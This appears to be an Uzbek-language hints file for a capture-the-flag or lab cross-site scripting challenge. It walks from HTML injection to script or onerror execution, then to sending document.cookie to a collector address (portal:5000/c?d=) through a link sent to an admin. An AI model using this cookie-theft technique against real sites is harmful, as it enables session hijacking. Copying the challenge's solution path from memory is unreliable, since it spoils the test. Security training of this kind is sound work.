# Maslahatlar

## 1-maslahat: qayerdan boshlash
Qidiruvga `<b>salom</b>` yozib ko'ring. Natijada so'z qalin chiqdimi? Demak, kiritgan matningiz HTML sifatida talqin qilinmoqda.

## 2-maslahat: JavaScript ishga tushirish
`<script>` tegini yoki rasm yuklanmaganda ishlaydigan `onerror` hodisasini sinab ko'ring. Avval oddiy `alert(1)` bilan isbotlang.

## 3-maslahat: cookie'ni yuborish
Brauzer `document.cookie` ni boshqa manzilga so'rov orqali yuborishi mumkin: `fetch(...)` yoki `new Image().src = ...`.
Manzil `http://portal:5000/c?d=` + cookie bo'lishi kerak. Havolani adminga yuborishdan oldin URL-encoding'ni unutmang
(brauzer manzil satridan nusxa olsangiz, u allaqachon kodlangan bo'ladi).
